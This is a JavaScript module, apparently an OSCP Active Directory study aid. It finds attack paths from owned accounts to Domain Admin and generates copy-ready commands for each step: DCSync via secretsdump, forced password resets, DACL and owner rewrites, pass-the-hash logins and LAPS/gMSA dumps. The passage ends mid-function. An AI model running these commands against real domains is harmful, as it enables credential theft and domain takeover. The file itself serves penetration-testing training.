/* Atlas Paths - the fixed query set. No Cypher: fifteen questions an OSCP AD
   set actually asks, each a plain function over graph.js.

     const Q = AtlasPaths.queries
     Q.run('owned-to-da', G, {owned: G.owned({creds}).set, target: i})

   Every result has the same shape, which the UI renders as-is:
     {id, title, empty, summary, rows: [{node, label, detail, path?, tags?}],
      paths: [path], highlight: [node index]}
   `summary` is one line either way: what was found, or - when `empty` - why
   nothing was, built from what the collection is missing (diagnose()), so an
   empty answer still says what to do next.

   Every query id has a test in tests/paths/queries.test.js; check.py fails
   the build otherwise. */
(function (root) {
  'use strict';

  const Gr = root.AtlasPaths && root.AtlasPaths.graph
    || (typeof require === 'function' ? require('./graph.js') : null);

  /* The Atlas card to open for each step of a path (check.py: every id
     exists). `hint` covers a step no card teaches. */
  const NEXT = {
    AdminTo: {card: 'v3-ad-7', label: 'PsExec / WMI / WinRM'},
    HasSession: {card: 'v3-sa-postwin', label: 'Admin on the box - dump the logged-on user'},
    CanRDP: {card: 'v3-ad-9a', label: 'RDP'},
    CanPSRemote: {card: 'v3-ad-7', label: 'WinRM'},
    ExecuteDCOM: {card: 'v3-ad-7', label: 'DCOM / WMI'},
    SQLAdmin: {card: 'v6-exp-mssql', label: 'MSSQL - xp_cmdshell'},
    Owns: {card: 'v3-ad-10', label: 'ACL abuse'},
    GenericAll: {card: 'v3-ad-10', label: 'ACL abuse'},
    GenericWrite: {card: 'v3-ad-10', label: 'ACL abuse'},
    WriteDacl: {card: 'v3-ad-10', label: 'ACL abuse'},
    WriteOwner: {card: 'v3-ad-10', label: 'ACL abuse'},
    AddMember: {card: 'v3-ad-10', label: 'ACL abuse - add to group'},
    AddSelf: {card: 'v3-ad-10', label: 'ACL abuse - add yourself'},
    AllExtendedRights: {card: 'v3-ad-10', label: 'ACL abuse'},
    ForceChangePassword: {card: 'v3-adx-11', label: 'ForceChangePassword'},
    AllowedToDelegate: {card: 'v3-ad-11', label: 'Constrained delegation'},
    AllowedToAct: {card: 'v3-ad-15c', label: 'RBCD'},
    GpLink: {card: 'v3-adx-1', label: 'GPO abuse'},
    DCSync: {card: 'v3-ad-14', label: 'DCSync'},
    ReadLAPSPassword: {card: 'v3-ad-15b', label: 'LAPS'},
    ReadGMSAPassword: {hint: "nxc ldap $DC_IP -u '<USER>' -p '<PASS>' --gmsa prints the gMSA's NT hash - pass it"},
  };

  const DEFAULT_TEMPLATE = 'No path found. Likely cause: %CAUSES%. Dump credentials from compromised boxes and re-import.';

  /* What the collection lacks, as the causes the empty-result line names. */
  function diagnose(G, ctx) {
    const causes = [];
    const owned = ctx.owned || new Set();
    const sessions = G.edges.filter(e => e[2] === G.K.HasSession).length;
    if (!owned.size) causes.push('no Owned users (add a domain cred to Loot or Mark Owned)');
    if (!sessions) causes.push('0 sessions in collection');
    const memberServers = G.nodes.map((n, i) => i).filter(i => G.nodes[i].type === 'Computer' && !G.nodes[i].isdc && !G.nodes[i].stub);
    if (memberServers.length && !memberServers.some(c => G.in(c).some(([, k]) => k === G.K.AdminTo)))
      causes.push(`no local-admin data for member servers (${memberServers.slice(0, 4).map(c => `${G.label(c)}: ${collectWhy(G, c, 'admins')}`).join(', ')}${memberServers.length > 4 ? ', ...' : ''})`);
    if (owned.size) {
      const rights = [...owned].some(o => [o, ...G.groupsOf(o)].some(x => G.out(x).some(([, k]) => k !== G.K.MemberOf)));
      if (!rights) causes.push('Owned users have no privileges');
    }
    causes.push('path goes through a box not an ACL');
    return causes;
  }
  /* one computer's collection result in words (parser.js collectState) */
  function collectWhy(G, c, what) {
    const st = (G.nodes[c].collect || {})[what] || 'absent';
    if (st === 'ok') return 'only local accounts in it';   // asked only where no domain principal came back
    if (st === 'empty') return 'collected but empty';
    if (st === 'absent') return 'not collected';
    return st.replace(/^failed: /, '');
  }
  const noPath = (G, ctx, lead) => (lead ? lead + ' ' : '') + DEFAULT_TEMPLATE.replace('%CAUSES%', diagnose(G, ctx).join(' / '));

  const users = G => G.nodes.map((n, i) => i).filter(i => G.nodes[i].type === 'User' && !G.nodes[i].stub);
  const CONTROL_KINDS = new Set(['GenericAll', 'GenericWrite', 'WriteDacl', 'WriteOwner', 'Owns', 'AllExtendedRights', 'ForceChangePassword']);
  const CONTROL_TARGETS = new Set(['User', 'Group', 'Computer', 'Domain']);
  const STOCK_GROUPS = new Set(['domain users', 'users', 'domain computers']);
  const ACCESS_GROUPS = /^(remote management users|remote desktop users)$/i;
  const shortGroup = n => String(n.name || '').split('@')[0].toLowerCase();
  function isStockGroup(n) {
    return n.type === 'Group' && (n.id === 'S-1-5-32-545'
      || (/^S-1-5-21-[\d-]+$/.test(n.id) && [513, 515].includes(Number(n.id.split('-').pop())))
      || STOCK_GROUPS.has(shortGroup(n)));
  }
  function outboundControl(G, i) {
    return [i, ...G.groupsOf(i)].flatMap(source => G.out(source)
      .filter(([target, kind]) => CONTROL_KINDS.has(G.kinds[kind]) && CONTROL_TARGETS.has(G.nodes[target].type))
      .map(([target, kind]) => ({source, target, kind: G.kinds[kind]})));
  }
  function nonDefaultGroups(G, i) {
    return [...G.groupsOf(i)].filter(g => !isStockGroup(G.nodes[g]));
  }
  /* [{service, host, use}] from a user's SPNs: 'MSSQLSvc/ms02.corp.local:1433' ->
     SQL Server on MS02. The host is the computer the account logs on to as a
     service, so the cracked password is tried THERE first, on that service. */
  const SPN_USE = [
    [/^mssql/i, 'MSSQL', 'log in to MSSQL there as it (sysadmin on its own instance): xp_cmdshell, then SeImpersonate'],
    [/^http/i, 'HTTP', 'the web app runs as it there: its password on WinRM/RDP, and whatever the app stores'],
    [/^(cifs|host)$/i, 'HOST/CIFS', 'its password on SMB and WinRM there'],
    [/^(ldap|dns)$/i, 'LDAP/DNS', 'a domain-controller service account: spray it everywhere'],
    [/^(term|wsman)/i, 'RDP/WinRM', 'RDP or WinRM there as it'],
    [/^exchange|^smtp|^imap/i, 'mail', 'its password on the mail box and in Exchange'],
  ];
  function spnHosts(G, i) {
    const out = []; const seen = new Set();
    for (const spn of (G.nodes[i].spns || [])) {
      const m = /^([^/]+)\/([^:/]+)/.exec(spn); if (!m) continue;
      const host = m[2].split('.')[0].toUpperCase();
      if (!host || seen.has(host) || host === 'CHANGEPW') continue;
      seen.add(host);
      const row = SPN_USE.find(([re]) => re.test(m[1])) || [null, m[1], 'its password on that host first'];
      out.push({service: row[1], host, use: row[2]});
    }
    return out;
  }
  const enabled = (G, i) => G.nodes[i].enabled !== false;
  const list = (G, xs, max) => {
    const a = [...xs].map(G.label);
    return a.length > (max || 4) ? a.slice(0, max || 4).join(', ') + ` +${a.length - (max || 4)} more` : a.join(', ');
  };
  const plural = (n, one, many) => `${n} ${n === 1 ? one : (many || one + 's')}`;
  const effUsers = (G, i) => (G.nodes[i].type === 'User' ? [i] : [...G.membersOf(i)].filter(m => G.nodes[m].type === 'User'));
  function result(q, data, ctx) {
    const rows = data.rows || [];
    const paths = data.paths || rows.map(r => r.path).filter(Boolean);
    const hl = new Set(data.highlight || rows.map(r => r.node).filter(n => n !== undefined));
    for (const p of paths) for (const n of p.nodes) hl.add(n);
    const hid = q.hideable && ctx && ctx.hideDefault ? ' (default-group routes hidden)' : '';
    return {id: q.id, title: q.title, empty: !!data.empty, summary: data.summary + hid, rows, paths, highlight: [...hl], hideable: !!q.hideable};
  }
  /* attach the card to open to every step */
  function withCards(p) {
    if (p) for (const s of p.steps) s.next = NEXT[s.kind] || null;
    return p;
  }

  /* shortest path from each Owned node to a target set */
  function fromOwned(G, ctx, targets, opts) {
    const rows = [];
    if (ctx.hideDefault) {          // route around default groups (never around a target)
      const tg = targets instanceof Set ? targets : new Set(targets);
      opts = Object.assign({}, opts, {avoid: new Set([...G.defaultGroups()].filter(g => !tg.has(g)))});
    }
    for (const o of ctx.owned || []) {
      const p = withCards(G.shortest([o], targets, opts));
      rows.push({node: o, label: G.label(o), path: p, detail: p ? `${plural(p.cost, 'hop')}` : 'no path'});
    }
    rows.sort((a, b) => (a.path ? a.path.cost : 1e9) - (b.path ? b.path.cost : 1e9));
    return rows;
  }

  const QUERIES = [
    {id: 'outbound-control', title: 'Owned outbound object control', needs: ['owned'],
      run(G, ctx) {
        const rows = [];
        for (const owner of ctx.owned || []) {
          if (!G.nodes[owner]) continue;
          for (const {source, target, kind} of outboundControl(G, owner)) {
            const membership = source === owner ? null : G.shortest([owner], [source], {kinds: [], free: ['MemberOf']});
            if (source !== owner && !membership) continue;
            const steps = [...(membership ? membership.steps : []), {from: source, to: target, kind}];
            const path = withCards({start: owner, end: target, nodes: [owner, ...(membership ? membership.nodes.slice(1) : []), target], steps, cost: 1});
            rows.push({node: target, label: `${G.label(owner)} → ${G.label(target)}`, path,
              detail: `${kind} on ${G.nodes[target].type}` + (source !== owner ? ` via ${G.label(source)}` : ''),
              tags: ['owned control', kind]});
          }
        }
        rows.sort((a, b) => (a.detail.includes('Domain') ? -1 : 0) - (b.detail.includes('Domain') ? -1 : 0) || a.label.localeCompare(b.label));
        if (!rows.length) return {empty: true, summary: ctx.owned && ctx.owned.size
          ? 'No Owned principal or its groups has outbound object control over a user, group, computer or domain.'
          : 'Mark a principal Owned to find its outbound object-control rights.'};
        return {rows, summary: `${plural(rows.length, 'outbound control right')} from Owned principals. Inspect the target and abuse the right from Kali.`};
      }},

    {id: 'non-default-groups', title: 'Non-default group memberships',
      run(G, ctx) {
        const rows = [];
        for (let i = 0; i < G.nodes.length; i++) {
          const n = G.nodes[i];
          if (!['User', 'Computer'].includes(n.type) || n.stub) continue;
          for (const g of nonDefaultGroups(G, i)) {
            const group = G.nodes[g];
            const name = shortGroup(group);
            const owned = !!(ctx.owned && ctx.owned.has(i));
            const controls = outboundControl(G, g).length > 0;
            const special = /^(backup operators|server operators|account operators|dnsadmins)$/i.test(name);
            const protectedGroup = G.isHighValue(g);
            const adminNamed = !protectedGroup && /admin|operator/.test(name);
            const access = ACCESS_GROUPS.test(name);
            const novelControl = controls && !protectedGroup;
            const category = novelControl ? 'group controls object' : protectedGroup || special ? 'privileged group'
              : adminNamed ? 'admin-named: verify rights' : access ? 'access group' : 'custom group';
            const path = withCards(G.shortest([i], [g], {kinds: [], free: ['MemberOf']}));
            rows.push({node: i, label: G.label(i), path, detail: `Member of ${G.label(g)}`,
              tags: [...(owned ? ['owned member'] : []), category, ...(n.enabled === false ? ['disabled'] : [])],
              priority: (owned ? 100 : 0) + (novelControl ? 80 : special ? 70 : adminNamed ? 60 : access ? 55 : protectedGroup ? 50 : 0)
                - (n.enabled === false ? 100 : 0)});
          }
        }
        rows.sort((a, b) => b.priority - a.priority || a.label.localeCompare(b.label));
        if (!rows.length) return {empty: true, summary: 'No user or computer belongs to a group outside Domain Users, Users and Domain Computers.'};
        return {rows, summary: `${plural(rows.length, 'non-default membership', 'non-default memberships')} across ${plural(new Set(rows.map(r => r.node)).size, 'principal')}. Check operator groups for privilege and Remote Management/Desktop Users for access.`};
      }},

    {id: 'owned-to-da', hideable: true, title: 'Shortest paths from Owned to Domain Admins', needs: ['owned'],
      run(G, ctx) {
        const rows = fromOwned(G, ctx, G.takeover());
        const hit = rows.filter(r => r.path);
        if (!hit.length) return {empty: true, rows, summary: noPath(G, ctx)};
        const best = hit[0];
        return {rows, summary: `${hit.length} of ${plural(rows.length, 'Owned account')} can reach Domain Admin ` +
          `(DA, EA, DCSync or admin on a DC); shortest: ${best.label} in ${plural(best.path.cost, 'hop')}`};
      }},

    {id: 'owned-to-target', hideable: true, title: 'Shortest path from Owned to a target', needs: ['owned', 'target'],
      run(G, ctx) {
        const t = ctx.target;
        if (t === undefined || t < 0) return {empty: true, summary: 'Pick a target node (click one, or search) to find a path to it.'};
        const rows = fromOwned(G, ctx, new Set([t]));
        const hit = rows.filter(r => r.path);
        if (!hit.length) return {empty: true, rows, highlight: [t], summary: noPath(G, ctx, `No Owned account reaches ${G.label(t)}.`)};
        return {rows, highlight: [t], summary: `${hit.length} of ${plural(rows.length, 'Owned account')} can reach ${G.label(t)}; ` +
          `shortest: ${hit[0].label} in ${plural(hit[0].path.cost, 'hop')}`};
      }},

    {id: 'da-ea', title: 'Who is Domain Admin / Enterprise Admin',
      run(G) {
        const rows = [];
        for (const [what, groups] of [['Domain Admin', G.daGroups()], ['Enterprise Admin', G.eaGroups()]]) {
          for (const g of groups) for (const u of effUsers(G, g)) {
            const via = G.shortest([u], [g], {kinds: [], free: ['MemberOf']});
            rows.push({node: u, label: G.label(u), detail: what + (enabled(G, u) ? '' : ' (disabled)'), path: via, tags: [what]});
          }
        }
        const da = new Set(rows.filter(r => r.detail.startsWith('Domain')).map(r => r.node));
        const ea = new Set(rows.filter(r => r.detail.startsWith('Enterprise')).map(r => r.node));
        if (!rows.length) return {empty: true, summary: 'No Domain Admins or Enterprise Admins members in the collection - is groups.json missing?'};
        return {rows, summary: `${plural(da.size, 'Domain Admin')} (${list(G, da)}), ${plural(ea.size, 'Enterprise Admin')} (${list(G, ea)})`};
      }},

    {id: 'local-admin', title: 'Local admin: who is admin where',
      run(G, ctx) {
        const rows = [];
        const comps = G.nodes.map((n, i) => i).filter(i => G.nodes[i].type === 'Computer' && !G.nodes[i].stub);
        let withData = 0;
        for (const c of comps) {
          const direct = G.in(c).filter(([, k]) => k === G.K.AdminTo).map(([s]) => s);
          if (direct.length) withData++;
          const eff = new Set(direct.flatMap(p => effUsers(G, p)));
          const owned = [...eff].filter(u => ctx.owned && ctx.owned.has(u));
          rows.push({node: c, label: G.label(c), tags: owned.length ? ['owned admin'] : [],
            detail: direct.length ? `${list(G, direct, 6)} -> ${plural(eff.size, 'user')}` + (owned.length ? `; Owned: ${list(G, owned)}` : '')
              : `no local-admin data (${collectWhy(G, c, 'admins')})`});
        }
        if (!withData) return {empty: true, rows, summary: 'No local-admin data: bloodhound-python as a low-priv user cannot read local groups on Server 2016+. Collect with SharpHound as admin on the box, or check by hand: nxc smb <ip> -u <user> -p <pass> (Pwn3d!).'};
        const ownedHits = rows.filter(r => r.tags.length).length;
        return {rows, summary: `Local-admin data for ${withData} of ${plural(comps.length, 'computer')}` +
          (ownedHits ? `; Owned accounts are admin on ${plural(ownedHits, 'computer')}` : '; no Owned account is admin anywhere') +
          (withData < comps.length ? ` - ${comps.length - withData} without data (check them with nxc)` : '')};
      }},

    {id: 'kerberoastable', title: 'Kerberoastable users (with/without path to DA)',
      run(G, ctx) {
        const r = G.reach(G.takeover());
        const rows = users(G).filter(i => G.nodes[i].hasspn && enabled(G, i) && G.nodes[i].sam !== 'krbtgt').map(i => {
          const p = withCards(G.pathFrom(r, i));
          const hv = G.isHighValue(i);
          const control = outboundControl(G, i).length > 0;
          const svc = spnHosts(G, i);
          // The SPN names the host the account serves: on the lab sets that is
          // the path even when a low-priv collection drew no edge (it cannot read
          // local groups on member hosts). Crack it, then use that service there.
          const hint = svc.map(h => `runs ${h.service} on ${h.host}: crack, then ${h.use}`).join('; ');
          return {node: i, label: G.label(i), path: p,
            tags: [hv ? 'high value' : '', control ? 'outbound control' : '', p ? 'path to DA' : '', ...svc.map(h => `service on ${h.host}`)].filter(Boolean),
            detail: (G.nodes[i].spns || []).slice(0, 2).join(', ') + (p ? ` - ${plural(p.cost, 'hop')} to DA` : ' - no path to DA in the graph')
              + (hint ? ` - ${hint}` : '')};
        });
        rows.sort((a, b) => (a.path ? a.path.cost : 1e9) - (b.path ? b.path.cost : 1e9));
        if (!rows.length) return {empty: true, summary: 'No kerberoastable accounts: no enabled user carries an SPN (krbtgt does not count).'};
        const withPath = rows.filter(x => x.path).length;
        const reachable = ctx.owned && ctx.owned.size ? ` Any domain user can roast them - you hold ${plural(ctx.owned.size, 'Owned account')}.` : '';
        return {rows, summary: `${plural(rows.length, 'kerberoastable account')} (${list(G, rows.map(x => x.node))}) - ${withPath} with a path to Domain Admin.${reachable}`};
      }},

    {id: 'asrep', title: 'AS-REP roastable users',
      run(G) {
        const rows = users(G).filter(i => G.nodes[i].asrep && enabled(G, i))
          .map(i => ({node: i, label: G.label(i), detail: 'DONT_REQ_PREAUTH' + (G.isHighValue(i) ? ' - high value' : ''), tags: G.isHighValue(i) ? ['high value'] : []}));
        if (!rows.length) return {empty: true, summary: 'No AS-REP roastable accounts: no enabled user has DONT_REQ_PREAUTH set.'};
        return {rows, summary: `${plural(rows.length, 'AS-REP roastable account')}: ${list(G, rows.map(x => x.node), 6)} - no credential needed to roast them.`};
      }},

    {id: 'pwnotreqd', title: 'Password-not-required accounts',
      run(G) {
        const rows = users(G).filter(i => G.nodes[i].pwnotreqd && enabled(G, i))
          .map(i => ({node: i, label: G.label(i), detail: 'PASSWD_NOTREQD' + (G.isHighValue(i) ? ' - high value' : ''), tags: G.isHighValue(i) ? ['high value'] : []}));
        if (!rows.length) return {empty: true, summary: 'No enabled account has PASSWD_NOTREQD set.'};
        return {rows, summary: `${plural(rows.length, 'account')} may have an empty password (${list(G, rows.map(x => x.node), 4)}) - ` +
          `try each with an empty password (nxc smb $DC_IP -u users.txt -p '' --continue-on-success). The flag allows a blank password, it does not prove one.`};
      }},

    {id: 'acl-to-da', hideable: true, title: 'ACL path to DA within 4 hops from any Owned', needs: ['owned'],
      run(G, ctx) {
        const opts = {kinds: Gr.ACL_KINDS, free: ['MemberOf'], maxCost: 4};
        const rows = fromOwned(G, ctx, G.takeover(), opts);
        for (const r of rows) if (r.path) r.detail = `${plural(r.path.cost, 'ACL hop')} (group membership counted free)`;
        const hit = rows.filter(r => r.path);
        if (!hit.length) return {empty: true, rows, summary: noPath(G, ctx, 'No ACL-only path to Domain Admin within 4 hops.')};
        return {rows, summary: `${hit.length} of ${plural(rows.length, 'Owned account')} can reach Domain Admin by ACLs alone; fewest: ${hit[0].label} in ${plural(hit[0].path.cost, 'ACL hop')}`};
      }},

    {id: 'forcechange-chains', hideable: true, title: 'ForceChangePassword chains to a high-value target', needs: ['owned'],
      run(G, ctx) {
        const hvUsers = new Set([...G.highValue()].filter(i => G.nodes[i].type === 'User'));
        const opts = {kinds: ['ForceChangePassword'], free: ['MemberOf']};
        const rows = fromOwned(G, ctx, hvUsers, opts);
        for (const r of rows) if (r.path) r.detail = `${plural(r.path.cost, 'password reset')} to ${G.label(r.path.end)}`;
        // every reset right on a high-value account, owned or not: the chain may start from a user you get later
        const all = G.edges.filter(e => e[2] === G.K.ForceChangePassword && hvUsers.has(e[1]));
        const extra = all.map(([s, d]) => ({node: d, label: G.label(d), detail: `${G.label(s)} can reset it`, tags: ['reset right']}));
        const hit = rows.filter(r => r.path);
        if (!hit.length) {
          return {empty: true, rows: [...rows, ...extra],
            summary: all.length ? `No Owned account can reset a high-value password yet, but ${plural(all.length, 'principal')} can (${list(G, all.map(e => e[0]))}) - own one of them.`
              : noPath(G, ctx, 'No ForceChangePassword right on any high-value account.')};
        }
        return {rows: [...rows, ...extra], summary: `${hit.length} of ${plural(rows.length, 'Owned account')} can reset their way to a high-value account; shortest: ${hit[0].label} -> ${G.label(hit[0].path.end)}`};
      }},

    {id: 'dcsync', title: 'Who can DCSync',
      run(G, ctx) {
        const rows = [];
        const DEFAULT = i => {
          const n = G.nodes[i], rid = Number(String(n.id).split('-').pop());
          return n.isdc || /(^|-)S-1-5-9$/i.test(n.id) || (n.type === 'Group' && ([512, 516, 519].includes(rid) && /^S-1-5-21-/i.test(n.id)
            || /S-1-5-32-544$/i.test(n.id)));
        };
        const doms = G.nodes.map((n, i) => i).filter(i => G.nodes[i].type === 'Domain');
        for (const d of doms) {
          for (const [s, k] of G.in(d)) {
            if (k !== G.K.DCSync) continue;
            const eff = (G.nodes[s].type === 'Group' ? [...G.membersOf(s)].filter(m => G.nodes[m].type === 'User' || G.nodes[m].type === 'Computer') : [s]).filter(u => enabled(G, u));
            const def = DEFAULT(s);
            const owned = eff.filter(u => ctx.owned && ctx.owned.has(u));
            rows.push({node: s, label: G.label(s), tags: [def ? 'default' : 'non-default', owned.length ? 'owned' : ''].filter(Boolean),
              detail: (def ? 'default holder' : 'NON-DEFAULT') + (G.nodes[s].type === 'Group' ? ` - ${plural(eff.length, 'member')}${eff.length ? ': ' + list(G, eff) : ''}` : '')
                + (owned.length ? ` - Owned: ${list(G, owned)}` : ''),
              path: withCards({start: s, end: d, cost: 1, steps: [{from: s, to: d, kind: 'DCSync'}], nodes: [s, d]})});
          }
        }
        rows.sort((a, b) => (a.tags.includes('default') ? 1 : 0) - (b.tags.includes('default') ? 1 : 0));
        const odd = rows.filter(r => !r.tags.includes('default'));
        if (!rows.length) return {empty: true, summary: 'No DCSync holder in the collection - domains.json or its ACEs are missing; re-collect with -c All (or DCOnly).'};
        const ownedHit = rows.filter(r => r.tags.includes('owned'));
        if (!odd.length) return {rows, summary: `Domain only has the default DCSync holders (${list(G, rows.map(r => r.node), 6)}) - no non-default holders found.` +
          (ownedHit.length ? ' An Owned account is among them: DCSync now.' : '')};
        return {rows, summary: `${plural(odd.length, 'non-default DCSync holder')}: ${list(G, odd.map(r => r.node))}` +
          (ownedHit.length ? ' - an Owned account can DCSync now.' : ' - own one and DCSync the domain.')};
      }},

    {id: 'laps-gmsa', title: 'Who can ReadLAPSPassword / ReadGMSAPassword',
      run(G, ctx) {
        const rows = G.edges.filter(e => e[2] === G.K.ReadLAPSPassword || e[2] === G.K.ReadGMSAPassword).map(([s, d, k]) => {
          const eff = effUsers(G, s);
          const owned = eff.filter(u => ctx.owned && ctx.owned.has(u));
          return {node: s, label: G.label(s), tags: owned.length ? ['owned'] : [],
            detail: `${G.kinds[k] === 'ReadLAPSPassword' ? 'LAPS on' : 'gMSA password of'} ${G.label(d)}` + (G.nodes[s].type === 'Group' ? ` (${plural(eff.length, 'user')})` : '') + (owned.length ? ` - Owned: ${list(G, owned)}` : ''),
            path: withCards({start: s, end: d, cost: 1, steps: [{from: s, to: d, kind: G.kinds[k]}], nodes: [s, d]})};
        });
        if (!rows.length) return {empty: true, summary: 'No ReadLAPSPassword or ReadGMSAPassword rights collected - LAPS / gMSA not deployed, or not readable by the account that collected.'};
        const owned = rows.filter(r => r.tags.length).length;
        return {rows, summary: `${plural(rows.length, 'LAPS / gMSA read right')}` + (owned ? `; ${owned} held by an Owned account - read it now.` : '; none held by an Owned account yet.')};
      }},

    {id: 'unconstrained', title: 'Unconstrained delegation computers',
      run(G) {
        const all = G.nodes.map((n, i) => i).filter(i => G.nodes[i].type === 'Computer' && G.nodes[i].unconstrained);
        const rows = all.filter(i => !G.nodes[i].isdc).map(i => ({node: i, label: G.label(i), detail: (G.nodes[i].os || 'computer') + ' - TRUSTED_FOR_DELEGATION'}));
        const dcs = all.length - rows.length;
        if (!rows.length) return {empty: true, summary: `Only ${dcs ? 'the DCs have' : 'no computer has'} unconstrained delegation (normal) - nothing to abuse here.`};
        return {rows, summary: `${plural(rows.length, 'non-DC computer')} with unconstrained delegation: ${list(G, rows.map(r => r.node))} - admin there captures any TGT that authenticates to it (DCs excluded: ${dcs}).`};
      }},

    {id: 'high-value', title: 'High-value targets (DAs + nested + protected groups)',
      run(G, ctx) {
        const rows = [];
        const groups = G.hvGroups();
        for (const g of groups) {
          const eff = [...G.membersOf(g)].filter(m => G.nodes[m].type === 'User' || G.nodes[m].type === 'Computer');
          rows.push({node: g, label: G.label(g), detail: eff.length ? `${plural(eff.length, 'member')}: ${list(G, eff, 6)}` : 'no members', tags: ['group']});
        }
        const accounts = [...G.highValue()].filter(i => (G.nodes[i].type === 'User' || G.nodes[i].type === 'Computer') && enabled(G, i));
        const owned = accounts.filter(i => ctx.owned && ctx.owned.has(i));
        for (const i of accounts) rows.push({node: i, label: G.label(i), detail: G.nodes[i].isdc ? 'domain controller' : 'in a protected group', tags: ctx.owned && ctx.owned.has(i) ? ['owned'] : []});
        if (!rows.length) return {empty: true, summary: 'No protected groups in the collection - is groups.json missing?'};
        // The list includes every protected group, but the canvas should show
        // why accounts are high value: their direct or nested MemberOf chains.
        // Bound the graph work for large imports; the result list stays complete.
        const graphAccounts = accounts.slice(0, 40), paths = [];
        for (const i of graphAccounts) {
          const memberships = G.groupsOf(i);
          for (const g of groups) {
            if (!memberships.has(g)) continue;
            const p = G.shortest([i], [g], {kinds: [], free: ['MemberOf']});
            if (p) paths.push(p);
          }
        }
        return {rows, paths, highlight: graphAccounts,
          summary: `${plural(groups.size, 'protected group')}, ${plural(accounts.length, 'high-value account')} (${list(G, accounts, 5)})` +
            (owned.length ? ` - Owned: ${list(G, owned)}` : '') +
            (accounts.length > graphAccounts.length ? `; graph shows first ${graphAccounts.length} accounts, list is complete` : '')};
      }},
  ];

  /* ---- copy-ready command per path step ----
     stepCommands(G, path, env) -> one string (or null) per step, filled with
     the real names. env: {dcIp, ipFor(computerIdx), secretFor(nodeIdx) ->
     {kind: 'password'|'nt', value} | null}. The actor is the last user or
     computer at or before the step (the account you act as); its secret comes
     from Loot, else a visible '<PASS>' to fill in. Syntax matches the cards
     (v3-ad-10, v3-adx-11, v3-ad-14, v3-ad-15b) and this Kali's tools: samba
     net (--pw-nt-hash), impacket dacledit / owneredit / secretsdump / psexec
     / mssqlclient (-hashes), nxc (-H), evil-winrm (-H), xfreerdp3 (/pth:). */
  const q = v => "'" + String(v).replace(/'/g, "'\\''") + "'";
  function stepCommands(G, p, env) {
    env = env || {};
    if (!p) return [];
    const dc = env.dcIp || '$DC_IP';               // never <DC_IP>: unfilled, < is a shell redirect
    const NEWPW = 'NewPassword123!';
    const reset = new Set();                         // accounts this path has already set the password of
    const nameOf = i => {
      const n = G.nodes[i];
      if (n.type === 'User' || n.type === 'Computer') return n.sam || n.name;
      return String(n.name || '').split('@')[0];      // groups: the bare group name net rpc wants
    };
    const hostOf = i => (env.ipFor && env.ipFor(i)) || String(G.nodes[i].name || '').toLowerCase();
    return p.steps.map((s, k) => {
      const a = actorOf(G, p, k);
      /* a group never runs a command - its members do (stepCommandSets lists them) */
      if (!isAccount(G, a)) return null;
      return oneStep(G, s, a, env, reset, dc, nameOf, hostOf);
    });
  }
  const isAccount = (G, i) => i >= 0 && ['User', 'Computer'].includes(G.nodes[i].type);
  /* the account acting at step k: the last user or computer at or before it, else the start */
  function actorOf(G, p, k) {
    let a = p.steps[k].from;
    for (let j = k; j >= 0 && !isAccount(G, a); j--) a = p.steps[j].from;
    return isAccount(G, a) ? a : p.start;
  }
  function oneStep(G, s, a, env, reset, dc, nameOf, hostOf) {
    const NEWPW = 'NewPassword123!';
    {
      const A = nameOf(a), dom = String(G.nodes[a].domain || G.nodes[s.to].domain || '<DOMAIN>').toLowerCase();
      const sec = reset.has(a) ? {kind: 'password', value: NEWPW} : (env.secretFor && env.secretFor(a)) || null;
      const nt = sec && sec.kind === 'nt' ? sec.value : null, pw = sec && sec.kind === 'password' ? sec.value : '<PASS>';
      const imp = at => (nt ? `-hashes :${nt} ${q(dom)}/${q(A)}` : `${q(dom)}/${q(A)}:${q(pw)}`) + (at ? '@' + at : '');
      const net = nt ? `--pw-nt-hash -U ${q(dom + '/' + A + '%' + nt)}` : `-U ${q(dom + '/' + A + '%' + pw)}`;
      const nxc = nt ? `-u ${q(A)} -H ${q(nt)}` : `-u ${q(A)} -p ${q(pw)}`;
      const T = s.to, tt = G.nodes[T].type, Tn = nameOf(T);
      const dn = 'DC=' + dom.split('.').join(',DC=');
      /* what full control over the target is cashed in as: a password reset
         (user - and later steps act as that user with the new password), a
         group add (group), DCSync (domain) */
      const cashIn = () => {
        if (tt === 'User') { reset.add(T); return `net rpc password ${q(Tn)} ${q(NEWPW)} ${net} -S ${dc}`; }
        if (tt === 'Group') return `net rpc group addmem ${q(Tn)} ${q(A)} ${net} -S ${dc}`;
        if (tt === 'Domain') return `impacket-secretsdump ${imp(dc)} -just-dc-user administrator`;
        return null;
      };
      const fullControl = () => (tt === 'Domain'
        ? `impacket-dacledit -action write -rights DCSync -principal ${q(A)} -target-dn ${q(dn)} ${imp()} -dc-ip ${dc}`
        : `impacket-dacledit -action write -rights FullControl -principal ${q(A)} -target ${q(Tn)} ${imp()} -dc-ip ${dc}`);
      const then = (first, next) => (next ? `${first} && ${next}` : first);
      switch (s.kind) {
        case 'ForceChangePassword':
          reset.add(T);
          return `net rpc password ${q(Tn)} ${q(NEWPW)} ${net} -S ${dc}`;
        case 'GenericAll': case 'AllExtendedRights':
          return cashIn();
        case 'GenericWrite': case 'AddMember': case 'AddSelf':
          return tt === 'Group' ? cashIn() : null;
        case 'WriteDacl': case 'Owns':
          return then(fullControl(), cashIn());
        case 'WriteOwner':
          return then(then(`impacket-owneredit -action write -new-owner ${q(A)} -target ${q(Tn)} ${imp()} -dc-ip ${dc}`, fullControl()), cashIn());
        case 'DCSync':
          return `impacket-secretsdump ${imp(dc)} -just-dc-user administrator`;
        case 'ReadLAPSPassword':
          return `nxc ldap ${dc} ${nxc} -d ${dom} -M laps`;
        case 'ReadGMSAPassword':
          return `nxc ldap ${dc} ${nxc} -d ${dom} --gmsa`;
        case 'AdminTo':
          return `impacket-psexec ${imp(hostOf(T))}`;
        case 'CanPSRemote':
          return `evil-winrm -i ${hostOf(T)} ` + (nt ? `-u ${q(A)} -H ${q(nt)}` : `-u ${q(A)} -p ${q(pw)}`);
        case 'CanRDP':
          return `xfreerdp3 /v:${hostOf(T)} /u:${q(A)} /d:${dom} ` + (nt ? `/pth:${nt}` : `/p:${q(pw)}`) + ' /cert:ignore /dynamic-resolution';
        case 'SQLAdmin':
          return `impacket-mssqlclient ${imp(hostOf(T))} -windows-auth`;
        default:
          return null;
      }
    }
  }

  /* Per step, the lines to copy, each labelled with the account that runs it:
     [{who, label, command, inLoot, active, warn}] or null. Where the path
     starts at a group (a DCSync or LAPS holder), every member that can log
     in gets its own line - the member's Loot secret fills it, else '<PASS>'
     shows; the Active cred comes first. A machine account without its hash
     in Loot carries the chicken-and-egg warning. */
  function stepCommandSets(G, p, env) {
